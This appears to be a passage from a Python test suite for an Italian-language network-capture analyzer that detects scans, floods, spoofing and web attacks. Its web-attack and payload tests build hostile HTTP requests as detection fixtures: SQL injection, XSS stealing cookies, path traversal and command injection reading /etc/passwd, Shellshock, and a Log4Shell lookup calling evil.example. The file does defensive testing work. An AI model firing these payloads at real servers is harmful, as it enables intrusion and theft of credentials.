                         {"key": "b", "severity": "critica", "src": "1.1.1.1", "title": "Scansione di porte: 60000 porte provate"}],
               "counts": {"critica": 1, "alta": 0, "media": 0, "bassa": 1}}
        rule = {"id": "r", "status": "falso_positivo", "note": "", "src": ""}
        out = triage.apply(res, {}, None, lambda f: rule)
        by = {f["key"]: f for f in out["items"]}
        self.assertEqual((by["a"]["triage"] or {}).get("status"), "falso_positivo")
        self.assertIsNone(by["b"]["triage"])
        self.assertEqual(out["counts"]["critica"], 1)

    def test_weird_and_notice_without_uid_column(self):
        import duckdb
        import findings
        db = duckdb.connect(":memory:")
        db.execute("CREATE TABLE zeek_weird (ts DOUBLE, name VARCHAR)")
        db.execute("INSERT INTO zeek_weird VALUES (1, 'dns_unmatched_msg'), (2, 'dns_unmatched_msg')")
        db.execute("CREATE TABLE zeek_notice (ts DOUBLE, note VARCHAR, msg VARCHAR)")
        db.execute("INSERT INTO zeek_notice VALUES (1, 'Scan::Port_Scan', 'x')")
        self.assertEqual([f["title"] for f in findings.weird(db)], ["Anomalia di protocollo: dns_unmatched_msg ×2"])
        self.assertEqual(len(list(findings.notices(db))), 1)

    def test_charts_with_bytes(self):
        import json
        conn = [{"ts": 1.0 + i, "uid": f"U{i}", "id.orig_h": "10.0.0.1", "id.resp_h": f"1.1.1.{i % 3}", "id.resp_p": 443,
                 "proto": "tcp", "service": "ssl", "duration": 0.5 * (i + 1), "orig_bytes": 100 * i, "resp_bytes": 1000}
                for i in range(30)]
        (self.dir / "conn.log").write_text("".join(json.dumps(c) + "\n" for c in conn))
        real_data, app.DATA = app.DATA, self.dir / "data"
        try:
            folder = app.DATA / "j1"
            (folder / "abc").mkdir(parents=True)
            with duckdb.connect(str(folder / "abc" / "zeek.duckdb")) as db:
                engine.load_zeek_logs(db, self.dir)
            app.jobs["j1"] = {"id": "j1", "sha256": "abc", "zeek": "pronto", "index": "in corso"}
            client = TestClient(app.app, base_url="http://127.0.0.1")
            charts = client.get("/api/jobs/j1/charts").json()
            self.assertTrue(charts["bytes"])
            self.assertEqual(charts["hosts"][0]["host"], "10.0.0.1")
            self.assertEqual(sum(h["n"] for h in charts["sizes"]), 30)
            self.assertEqual(sum(h["n"] for h in charts["durations"]), 30)
            net = client.get("/api/jobs/j1/network?limit=10").json()
            self.assertTrue(net["bytes"])
            self.assertEqual(len(net["edges"]), 3)
            self.assertIn("bytes", client.get("/api/jobs/j1/overview").json()["timeline"])
        finally:
            app.jobs.pop("j1", None)
            app.memo.clear()
            app.DATA = real_data

    def test_payload(self):
        e = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")
        up = e / IP(src="10.0.0.1", dst="10.0.0.2") / TCP(sport=4000, dport=80, flags="PA", seq=1)
        down = e / IP(src="10.0.0.2", dst="10.0.0.1") / TCP(sport=80, dport=4000, flags="PA", seq=9)
        request = (b"POST /login?u=a' or '1'='1 HTTP/1.1\r\nAuthorization: Basic c2VncmV0bw==\r\n"
                   b"Cookie: sid=abc123\r\n\r\nuser=mario&password=segreto")
        pkts = [up / request, up / request, down / b"HTTP/1.1 200 OK\r\n\r\nroot /bin/bash",
                e / IP(src="10.0.0.1", dst="10.0.0.2") / TCP(sport=5000, dport=502, flags="PA") /
                bytes.fromhex("000100000006010600100007")]
        for i, p in enumerate(pkts):
            p.time = 100 + i
        pcap = self.dir / "p.pcap"
        wrpcap(str(pcap), pkts)
        engine.build_index(pcap, self.dir)
        conn = {"uid": "A", "id.orig_h": "10.0.0.1", "id.orig_p": 4000, "id.resp_h": "10.0.0.2",
                "id.resp_p": 80, "proto": "tcp", "ts": 100.0, "duration": 5.0}
        with duckdb.connect(str(self.dir / "packets.duckdb"), read_only=True) as db:
            got = payloads.extract(db, pcap, conn)
            ot = payloads.extract(db, pcap, dict(conn, **{"id.orig_p": 5000, "id.resp_p": 502}))
        client, server = got["streams"]
        self.assertEqual(client["bytes"], len(request))  # ritrasmissione scartata
        for secret in ("c2VncmV0bw", "abc123", "segreto"):
            self.assertNotIn(secret, ai.compact([got]))
        self.assertIn("possibile SQL injection", client["indicators"])
        self.assertIn("comandi di shell", server["indicators"])
        self.assertEqual(ot["industrial"][0]["modbus.func_code"], "6")
        self.assertLessEqual(len(ai.compact([got, got, got], 2000)), 2000)

    def test_web_attacks(self):
        import webattacks
        e = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")
        cli = e / IP(src="203.0.113.9", dst="10.0.0.80") / TCP(sport=4000, dport=80, flags="PA")
        srv = e / IP(src="10.0.0.80", dst="203.0.113.9") / TCP(sport=80, dport=4000, flags="PA")
        bodies = [b"GET /search?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1\r\nHost: x\r\n\r\n",                       # XSS codificato
                  b"POST /comment HTTP/1.1\r\nHost: x\r\n\r\nmsg=<img src=x onerror=alert(document.cookie)>",             # XSS nel corpo
                  b"GET /item?id=1%20UNION%20SELECT%20user,pass%20FROM%20users HTTP/1.1\r\n\r\n",
                  b"GET /../../../../etc/passwd HTTP/1.1\r\n\r\n",
                  b"GET / HTTP/1.1\r\nUser-Agent: ${jndi:ldap://evil.example/a}\r\n\r\n",
                  b"GET /cgi-bin/x HTTP/1.1\r\nUser-Agent: () { :; }; /bin/bash -c 'id'\r\n\r\n",
                  b"GET /?ip=1.1.1.1;cat%20/etc/passwd HTTP/1.1\r\nUser-Agent: sqlmap/1.7\r\n\r\n",
                  b"GET /aoidjw?cookie=?cookie=mZjQ17NLXY8ZNBbJCS0O HTTP/1.1\r\nHost: 10.0.0.80\r\nOrigin: http://10.0.0.7\r\n\r\n",  # esfiltrazione
                  b"GET /index.html HTTP/1.1\r\nHost: sito\r\nUser-Agent: Mozilla/5.0 (X11; Linux)\r\n\r\n"]  # lecito
        pkts = [cli / b for b in bodies] + [srv / b"HTTP/1.1 200 OK\r\n\r\n<html><script>var a=1;</script></html>"]  # risposta lecita con <script>
        for i, p in enumerate(pkts):
            p.time = 100 + i
        pcap = self.dir / "w.pcap"
        wrpcap(str(pcap), pkts)
        self.assertEqual([k for k, _ in webattacks.scan(bodies[-1], 80)], [])
        engine.build_index(pcap, self.dir)
        with duckdb.connect() as db:
            found = findings.detect(db, self.dir / "packets.duckdb")
        web = [f["title"] for f in found["items"] if f["category"] == "Attacchi web"]
        for name in ("Cookie inviato", "XSS", "SQL injection", "Path traversal", "Log4Shell", "Shellshock", "Command injection", "Strumento di attacco web"):
            self.assertTrue(any(t.startswith(name) for t in web), (name, web))
        xss = [f for f in found["items"] if f["title"].startswith("XSS")][0]
        self.assertNotIn("mZjQ17", " ".join(f["meaning"] for f in found["items"]))  # il cookie è oscurato
        self.assertIn("2 richieste", xss["title"])  # query codificata + corpo POST
        self.assertNotIn("<script>var a=1", " ".join(web))  # la risposta del server non conta
        # l'IA chiede il payload con una parola, con ip+peer o senza argomenti: nessun uid necessario
        import app as appmod
        seen = []
        items = [{"id": "P1", "title": "Scansione di porte", "category": "Ricognizione", "meaning": "", "uids": ["Cabcdefghijklmnop"],
                  "packet_filter": {}, "triage": None},
                 {"id": "P2", "title": "XSS: 2 richieste", "category": "Attacchi web", "meaning": "script", "uids": [],
                  "packet_filter": {"ip": "203.0.113.9", "peer": "10.0.0.80", "proto": "tcp", "port": 80}, "triage": None}]
        old_get, old_flow = appmod.get_findings, appmod.flow_payload
        appmod.get_findings = lambda job: {"items": items}
        appmod.flow_payload = lambda job, ip, peer, proto="", port=None: seen.append((ip, peer, proto, port)) or []
        try:
            appmod.read_payload("j", "xss")
            appmod.read_payload("j", {"ip": "1.1.1.1", "peer": "2.2.2.2", "porta": 80, "protocollo": "TCP"})
        finally:
            appmod.get_findings, appmod.flow_payload = old_get, old_flow
        self.assertEqual(seen, [("203.0.113.9", "10.0.0.80", "tcp", 80), ("1.1.1.1", "2.2.2.2", "tcp", 80)])
        with duckdb.connect(str(self.dir / "packets.duckdb")) as old:  # indice creato prima del rilevatore
            old.execute("DROP TABLE webhits")
        self.assertTrue(engine.ensure_web_hits(pcap, self.dir / "packets.duckdb"))
        self.assertFalse(engine.ensure_web_hits(pcap, self.dir / "packets.duckdb"))
        with duckdb.connect() as db:
            again = findings.detect(db, self.dir / "packets.duckdb")
        self.assertEqual(web, [f["title"] for f in again["items"] if f["category"] == "Attacchi web"])

    def test_packet_rules(self):
        e = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")
        pkts = []
        for i in range(40):  # smurf: 40 host rispondono a una vittima che non ha chiesto nulla
            pkts += [e / IP(src=f"10.0.0.{10 + i}", dst="10.0.0.5") / ICMP(type=0)] * 5
        pkts += [e / IP(src="10.0.0.5", dst="10.0.0.255") / ICMP(type=8)] * 6
        for i in range(60):  # normale: un monitor fa ping a 60 host e riceve 60 risposte
            pkts += [e / IP(src="10.0.1.1", dst=f"10.0.2.{i}") / ICMP(type=8),
                     e / IP(src=f"10.0.2.{i}", dst="10.0.1.1") / ICMP(type=0)]
        pkts += [Ether(src=m, dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, psrc="10.0.0.1", hwsrc=m) for m in
                 ("02:aa:00:00:00:01", "02:aa:00:00:00:02")]
        pkts += [e / IP(src=f"172.16.{i // 250}.{i % 250 + 1}", dst="10.0.0.2") / TCP(sport=1000 + i, dport=80, flags="S")
                 for i in range(1200)]
        pkts += [e / IP(src="10.0.0.66", dst="10.0.0.2") / TCP(sport=3000 + i, dport=80, flags=0) for i in range(12)]
        for i, p in enumerate(pkts):
            p.time = 1000 + i * 0.001
        pcap = self.dir / "r.pcap"
        wrpcap(str(pcap), pkts)
        engine.build_index(pcap, self.dir)
        with duckdb.connect() as db:
            found = findings.detect(db, self.dir / "packets.duckdb")
        self.assertEqual(found["skipped"], [])
        titles = [f["title"] for f in found["items"]]
        for expected in ("Possibile attacco smurf: 40 host rispondono a 10.0.0.5", "Echo ICMP verso un indirizzo di broadcast: 6",
                         "10.0.0.1 annunciato da 2 MAC diversi", "Possibile SYN flood su 10.0.0.2:80", "flag anomali"):
            self.assertTrue(any(expected in t for t in titles), (expected, titles))
        self.assertEqual(sum("smurf" in t for t in titles), 1)  # il monitor legittimo non è segnalato
        self.assertEqual(found["items"][0]["table"], "packets")
        self.assertEqual([f["packet_filter"]["ip"] for f in found["items"] if "smurf" in f["title"]], ["10.0.0.5"])

    def test_flood_burst_inside_long_capture(self):
        """Un'ondata breve in una cattura lunga si vede; lo stesso numero di SYN distribuito nel tempo no."""
        e = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")
        pkts = [e / IP(src="10.0.0.7", dst="10.0.0.2") / TCP(sport=999, dport=80, flags="S")]  # un SYN normale, molto prima
        pkts[0].time = 1000
        burst = [e / IP(src=f"172.16.0.{i % 250 + 1}", dst="10.0.0.2") / TCP(sport=1000 + i, dport=80, flags="S") for i in range(1200)]
        for i, p in enumerate(burst):
            p.time = 1700 + i * 0.0005
        slow = [e / IP(src=f"172.17.0.{i % 250 + 1}", dst="10.0.0.3") / TCP(sport=1000 + i, dport=80, flags="S") for i in range(1200)]
        for i, p in enumerate(slow):
            p.time = 1000 + i * 1.0  # 1 al secondo per 20 minuti
        pings = [e / IP(src="10.0.0.66", dst="10.0.0.2") / ICMP(type=8) for _ in range(1200)]
        for i, p in enumerate(pings):
            p.time = 1750 + i * 0.0005
        allp = pkts + burst + slow + pings
        pcap = self.dir / "burst.pcap"
        wrpcap(str(pcap), allp)
        engine.build_index(pcap, self.dir)
        with duckdb.connect() as db:
            titles = [f["title"] for f in findings.detect(db, self.dir / "packets.duckdb")["items"]]
        self.assertTrue(any("SYN flood su 10.0.0.2:80: 1200 SYN" in t for t in titles), titles)
        self.assertFalse(any("SYN flood su 10.0.0.3" in t for t in titles), titles)
        self.assertTrue(any("ICMP flood: 1200" in t for t in titles), titles)

    def test_land_syn_only_and_variety(self):
        e = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")
        pkts = [e / IP(src="10.0.0.9", dst="10.0.0.9") / TCP(sport=139, dport=139, flags="S")] * 30  # Land
        pkts += [e / IP(src=f"192.0.2.{i % 200 + 1}", dst="10.0.0.2") / TCP(sport=2000 + i, dport=22, flags="S")
                 for i in range(120)]  # solo SYN, poche centinaia: non è un "flood" da 1000
        pkts += [e / IP(src="127.0.0.1", dst="127.0.0.1") / TCP(sport=5, dport=5, flags="S")] * 10  # loopback: lecito
        for i, p in enumerate(pkts):
            p.time = 1000 + i * 0.01
        pcap = self.dir / "land.pcap"
        wrpcap(str(pcap), pkts)
        engine.build_index(pcap, self.dir)
        with duckdb.connect() as db:
            found = findings.detect(db, self.dir / "packets.duckdb")
        titles = [f["title"] for f in found["items"]]
        self.assertTrue(any("attacco Land su 10.0.0.9:139" in t for t in titles), titles)
        self.assertTrue(any("Raffica di SYN senza handshake su 10.0.0.2:22" in t for t in titles), titles)
        self.assertFalse(any("127.0.0.1" in t for t in titles), titles)
        # molte scansioni uguali non devono nascondere gli altri tipi
        many = [{"id": f"P{i}", "title": f"Scansione di porte: {20 + i} porte provate", "category": "Ricognizione",
                 "severity": "alta", "count": 100 - i} for i in range(30)]
        many.append({"id": "P99", "title": "Credenziali FTP in chiaro: 3", "category": "Accessi", "severity": "media", "count": 3})
        picked = findings.pick(many, 8)
        self.assertIn("P99", [f["id"] for f in picked])
        self.assertEqual(len(picked), 8)
        self.assertEqual({k["kind"]: k["n"] for k in findings.kinds(many)}["Scansione di porte"], 30)

    def test_triage_and_host_timeline(self):
        """Valutazione dei problemi (falso positivo/note) e cronologia di un host."""
        import json as _json
        def fake_zeek(pcap, log_dir):
            conn = [{"ts": 1700000000 + i, "uid": f"S{i}", "id.orig_h": "10.0.0.1", "id.orig_p": 4000 + i,
                     "id.resp_h": "10.0.0.2", "id.resp_p": 1000 + i, "proto": "tcp", "conn_state": "S0"} for i in range(25)]
            conn.append({"ts": 1700000100, "uid": "OK", "id.orig_h": "10.0.0.3", "id.orig_p": 5000, "id.resp_h": "10.0.0.1",
                         "id.resp_p": 80, "proto": "tcp", "service": "http", "conn_state": "SF", "duration": 1.5,
                         "orig_ip_bytes": 400, "resp_ip_bytes": 2000})
            (log_dir / "conn.log").write_text("".join(_json.dumps(r) + "\n" for r in conn))
            (log_dir / "dns.log").write_text(_json.dumps({"ts": 1700000050, "uid": "D1", "id.orig_h": "10.0.0.1", "id.orig_p": 5353,
                "id.resp_h": "10.0.0.9", "id.resp_p": 53, "query": "example.org", "qtype_name": "A", "rcode_name": "NOERROR",
                "answers": ["93.184.216.34"]}) + "\n")
            return 0.0
        path = self.dir / "t.pcap"
        wrpcap(str(path), sample())
        real_zeek, real_data = engine.run_zeek, app.DATA
        engine.run_zeek, app.DATA = fake_zeek, self.dir / "data"
        try:
            client = TestClient(app.app, base_url="http://127.0.0.1")
            head = {"x-pcap-analyzer": "1"}
            job = client.post("/api/jobs?name=t.pcap", content=path.read_bytes(), headers=head).json()
            url = f"/api/jobs/{job['id']}"
            for _ in range(100):
                if client.get(url).json()["status"] != "in corso":
                    break
                time.sleep(0.1)
            found = client.get(url + "/findings").json()
            scan = next(f for f in found["items"] if f["title"].startswith("Scansione di porte"))
            self.assertEqual(len(scan["key"]), 12)
            self.assertEqual(found["counts"]["bassa"], 1)
            # senza header: rifiutato; stato non valido: 400; problema inesistente: 404
            body = {"status": "falso_positivo", "note": "Scanner interno autorizzato"}
            self.assertEqual(client.put(f"{url}/triage/{scan['key']}", json=body).status_code, 403)
            self.assertEqual(client.put(f"{url}/triage/{scan['key']}", json={"status": "boh"}, headers=head).status_code, 400)
            self.assertEqual(client.put(f"{url}/triage/nonesiste", json=body, headers=head).status_code, 404)
            r = client.put(f"{url}/triage/{scan['key']}", json=body, headers=head).json()
            self.assertEqual(r["counts"]["alta"], 0)  # il falso positivo esce dai conteggi
            again = client.get(url + "/findings").json()
            mine = next(f for f in again["items"] if f["key"] == scan["key"])
            self.assertEqual(mine["triage"]["note"], "Scanner interno autorizzato")
            self.assertEqual(again["triage_counts"]["falso_positivo"], 1)
            self.assertEqual(client.get(url + "/network?problems=true").json()["nodes"], [])  # non colora i nodi
            self.assertTrue((app.DATA / job["id"] / "triage.json").exists())
            pdf = client.get(url + "/report")
            self.assertEqual(pdf.content[:4], b"%PDF")
            # cancellare la valutazione la ripristina
            client.put(f"{url}/triage/{scan['key']}", json={"status": "", "note": ""}, headers=head)
            self.assertEqual(client.get(url + "/findings").json()["counts"]["bassa"], 1)
            self.assertEqual(app.triage.load(app.DATA / job["id"]), {})

            # cronologia host: ordinata, filtri per tipo, paginazione, riepiloghi
            tl = client.get(url + "/host/10.0.0.1").json()
            self.assertEqual(tl["counts"]["conn"], 26)
            self.assertEqual(tl["counts"]["dns"], 1)
            self.assertEqual(tl["counts"]["problema"], 1)
            stamps = [e["ts"] for e in tl["events"]]
            self.assertEqual(stamps, sorted(stamps))
            self.assertEqual(tl["total"], 28)
            self.assertIn("DNS A example.org", next(e["text"] for e in tl["events"] if e["type"] == "dns"))
            self.assertEqual(tl["summary"]["connections"]["outgoing"], 25)
            self.assertEqual(tl["summary"]["connections"]["incoming"], 1)
            self.assertEqual(tl["summary"]["connections"]["bytes_received"], 400)  # il byte dell'unica entrata (verso 10.0.0.1)
            self.assertGreater(tl["summary"]["packets"]["packets"], 0)
            only = client.get(url + "/host/10.0.0.1?types=dns,problema").json()
            self.assertEqual({e["type"] for e in only["events"]}, {"dns", "problema"})
            page = client.get(url + "/host/10.0.0.1?limit=5&offset=5&desc=true").json()
            self.assertEqual(len(page["events"]), 5)
            self.assertTrue(page["events"][0]["ts"] >= page["events"][-1]["ts"])
            self.assertEqual(client.get(url + "/host/boh").status_code, 400)
            self.assertEqual(client.get(url + "/host/10.9.9.9").json()["total"], 0)
        finally:
            engine.run_zeek, app.DATA = real_zeek, real_data

    def test_perimeter_trusted_hosts_and_similar(self):
        """Perimetro globale, direzione delle connessioni, host fidati e valutazione di tutti i simili."""
        import json as _json
        import settings
        def fake_zeek(pcap, log_dir):
            conn = [{"ts": 1700000000 + i, "uid": f"S{i}", "id.orig_h": "10.0.0.1", "id.orig_p": 4000 + i,
                     "id.resp_h": "10.0.0.2", "id.resp_p": 1000 + i, "proto": "tcp", "conn_state": "S0", "history": "S"} for i in range(25)]
            conn.append({"ts": 1700000100, "uid": "OT", "id.orig_h": "10.0.0.77", "id.orig_p": 5000, "id.resp_h": "10.0.0.2",
                         "id.resp_p": 502, "proto": "tcp", "conn_state": "SF", "history": "ShADadfF"})
            conn.append({"ts": 1700000200, "uid": "MID", "id.orig_h": "8.8.8.8", "id.orig_p": 443, "id.resp_h": "10.0.0.2",
                         "id.resp_p": 5555, "proto": "tcp", "conn_state": "SF", "history": "DdAaFf"})  # cattura partita a metà
            (log_dir / "conn.log").write_text("".join(_json.dumps(r) + "\n" for r in conn))
            return 0.0
        path = self.dir / "p.pcap"
        wrpcap(str(path), sample())
        real_zeek, real_data, real_path = engine.run_zeek, app.DATA, settings.PATH
        engine.run_zeek, app.DATA, settings.PATH = fake_zeek, self.dir / "data", self.dir / "settings.json"
        settings._cache.clear()
        try:
            client = TestClient(app.app, base_url="http://127.0.0.1")
            head = {"x-pcap-analyzer": "1"}
            job = client.post("/api/jobs?name=p.pcap", content=path.read_bytes(), headers=head).json()
            url = f"/api/jobs/{job['id']}"
            for _ in range(100):
                if client.get(url).json()["status"] != "in corso":
                    break
                time.sleep(0.1)
            titles = lambda: [f["title"] for f in client.get(url + "/findings").json()["items"]]
            # predefinito: tutto privato = interno, nessun servizio industriale "esposto"
            self.assertFalse(any("industriale" in t for t in titles()))
            d = client.get(url + "/directions").json()
            self.assertEqual((d["counts"]["interna"], d["counts"]["inbound"], d["uncertain"]), (26, 1, 1))
            # voci non valide, senza header
            self.assertEqual(client.put("/api/settings", json={"perimeter": [{"net": "10.0.0.2"}]}).status_code, 403)
            bad = client.put("/api/settings", json={"perimeter": [{"net": "boh"}]}, headers=head)
            self.assertEqual(bad.status_code, 400)
            self.assertIn("non è un IP", bad.json()["detail"])
            # perimetro: solo 10.0.0.2 è mio -> 10.0.0.77 diventa esterno e il servizio OT risulta esposto, subito
            r = client.put("/api/settings", json={"perimeter": [{"net": "10.0.0.2", "name": "server"}]}, headers=head)
            self.assertEqual(r.status_code, 200)
            self.assertTrue(any("industriale" in t for t in titles()))
            d = client.get(url + "/directions").json()
            self.assertEqual((d["counts"]["inbound"], d["counts"]["interna"], d["counts"]["outbound"]), (27, 0, 0))
            self.assertEqual(client.get(url + "/logs/zeek_conn?direction=inbound").json()["total"], 27)
            self.assertEqual(client.get(url + "/logs/zeek_conn?direction=outbound").json()["total"], 0)
            self.assertEqual(client.get(url + "/logs/zeek_conn?direction=incerta").json()["total"], 1)
            self.assertEqual(client.get(url + "/logs/zeek_conn?direction=boh").status_code, 400)
            row = client.get(url + "/logs/zeek_conn?q=MID").json()["rows"][0]
            self.assertEqual(row["direzione"], "inbound?")
            self.assertEqual(settings.state().perimeter.name_of("10.0.0.2"), "server")
            self.assertTrue((self.dir / "settings.json").exists())
            # host fidato: il problema resta ma è messo da parte
            before = client.get(url + "/findings").json()
            self.assertEqual(before["counts"]["critica"], 1)
            client.put("/api/settings", json={"perimeter": [{"net": "10.0.0.2"}], "trusted": [{"net": "10.0.0.77", "note": "scanner OT"}]}, headers=head)
            after = client.get(url + "/findings").json()
            ot = next(f for f in after["items"] if "industriale" in f["title"])
            self.assertTrue(ot["trusted"])
            self.assertEqual(after["counts"]["critica"], 0)
            self.assertEqual(after["triage_counts"]["fidato"], 1)
            self.assertNotIn(ot["key"], [f["key"] for f in app.active_items(job["id"])])
            # una valutazione esplicita dell'analista prevale sul host fidato
            client.put(f"{url}/triage/{ot['key']}", json={"status": "confermato", "note": "ci penso io"}, headers=head)
            self.assertEqual(client.get(url + "/findings").json()["counts"]["critica"], 1)
            self.assertEqual(client.get(url + "/report").content[:4], b"%PDF")
            # tutti i simili
            scan = next(f for f in after["items"] if f["title"].startswith("Scansione di porte"))
            res = client.post(url + "/triage-similar", json={"key": scan["key"], "status": "falso_positivo", "note": "scanner"}, headers=head).json()
            self.assertGreaterEqual(res["changed"], 1)
            self.assertEqual(client.post(url + "/triage-similar", json={"key": "x"}, headers=head).status_code, 404)
            self.assertEqual(client.post(url + "/triage-similar", json={"key": scan["key"]}).status_code, 403)
            # svuotare le liste ripristina il comportamento predefinito
            client.put("/api/settings", json={"perimeter": [], "trusted": []}, headers=head)
            self.assertFalse(any("industriale" in t for t in titles()))
        finally:
            engine.run_zeek, app.DATA, settings.PATH = real_zeek, real_data, real_path
            settings._cache.clear()
            findings.use_settings(None)

    def test_api_flow(self):
        def fake_zeek(pcap, log_dir):  # qui Docker non c'è
            (log_dir / "conn.log").write_text(
                '{"ts":1700000000.25,"uid":"A","id.orig_h":"10.0.0.1","id.orig_p":4000,'
                '"id.resp_h":"10.0.0.2","id.resp_p":80,"proto":"tcp","conn_state":"S0"}\n')
            return 0.0
        path = self.dir / "a.pcap"
        wrpcap(str(path), sample())
        real_zeek, real_data = engine.run_zeek, app.DATA
        engine.run_zeek, app.DATA = fake_zeek, self.dir / "data"
        try:
            client = TestClient(app.app, base_url="http://127.0.0.1")
            self.assertEqual(client.post("/api/jobs", content=path.read_bytes()).status_code, 403)
            head = {"x-pcap-analyzer": "1"}
            self.assertEqual(client.post("/api/jobs", content=b"xxxx", headers=head).status_code, 400)
            job = client.post("/api/jobs?name=a.pcap", content=path.read_bytes(), headers=head).json()
            url = f"/api/jobs/{job['id']}"
            for _ in range(100):
                job = client.get(url).json()
                if job["status"] != "in corso":
                    break
                time.sleep(0.1)
            self.assertEqual(job["status"], "completato", job)
            self.assertEqual(client.get(url + "/logs/zeek_conn?q=s0").json()["total"], 1)
            flow = client.get(url + "/packets?ip=10.0.0.1&peer=10.0.0.2&proto=tcp&sport=4000&port=80").json()
            self.assertEqual([r["frame"] for r in flow["rows"]], [1])
            got = app.packet_sample(job["id"], {"ip": "10.0.0.1", "peer": "10.0.0.2"})  # approfondimento IA
            self.assertTrue(got and "src_ip" in got[0])
            self.assertEqual(app.search_rows(job["id"], "conn", "s0")[0]["uid"], "A")  # "conn" = zeek_conn
            self.assertIn("Dst Port: 443", client.get(url + "/packets/4").json()["text"])
            self.assertEqual(client.get(url + "/packets?ip=boh").status_code, 400)
            self.assertEqual(client.get(url + "/findings").json()["skipped"], [])
            self.assertEqual(client.get(url + "/payload?ref=A").json()[0]["uid"], "A")
            self.assertEqual(client.get(url + "/overview").json()["timeline"]["values"][0], 1)
            charts = client.get(url + "/charts").json()  # il Zeek finto non ha byte né durate
            self.assertEqual((charts["bytes"], charts["services"][0]["label"], charts["durations"]), (False, "tcp", []))
            net = client.get(url + "/network").json()
            self.assertEqual((len(net["nodes"]), len(net["edges"]), net["total"]), (2, 1, 1))
            self.assertEqual(len(client.get(url + "/network?host=10.0.0.1").json()["nodes"]), 2)
            self.assertEqual(client.get(url + "/network?problems=true").json()["nodes"], [])
            self.assertEqual(client.get(url + "/network?host=boh").status_code, 400)
            self.assertIn("10.0.0.0/24", client.get(url + "/matrix").json()["labels"])
            l2 = client.get(url + "/l2").json()
            self.assertEqual((len(l2["nodes"]), len(l2["edges"])), (2, 1))
            first = next(m for m in l2["macs"] if m["mac"] == "02:00:00:00:00:01")
            self.assertEqual(first["ip_count"], 2)
            self.assertEqual(client.get(url + "/packets?mac=02:00:00:00:00:01").json()["total"], 5)
            self.assertEqual(client.get(url + "/packets?mac=zz").status_code, 400)
            self.assertTrue(client.get(url + "/report").content.startswith(b"%PDF"))
            self.assertEqual(client.get(url + "/report?with_ai=true").status_code, 409)
            self.assertEqual(client.post(url + "/chat", json={"messages": []}).status_code, 403)
            self.assertEqual(client.delete(url, headers=head).status_code, 200)
        finally:
            engine.run_zeek, app.DATA = real_zeek, real_data


if __name__ == "__main__":
    unittest.main()
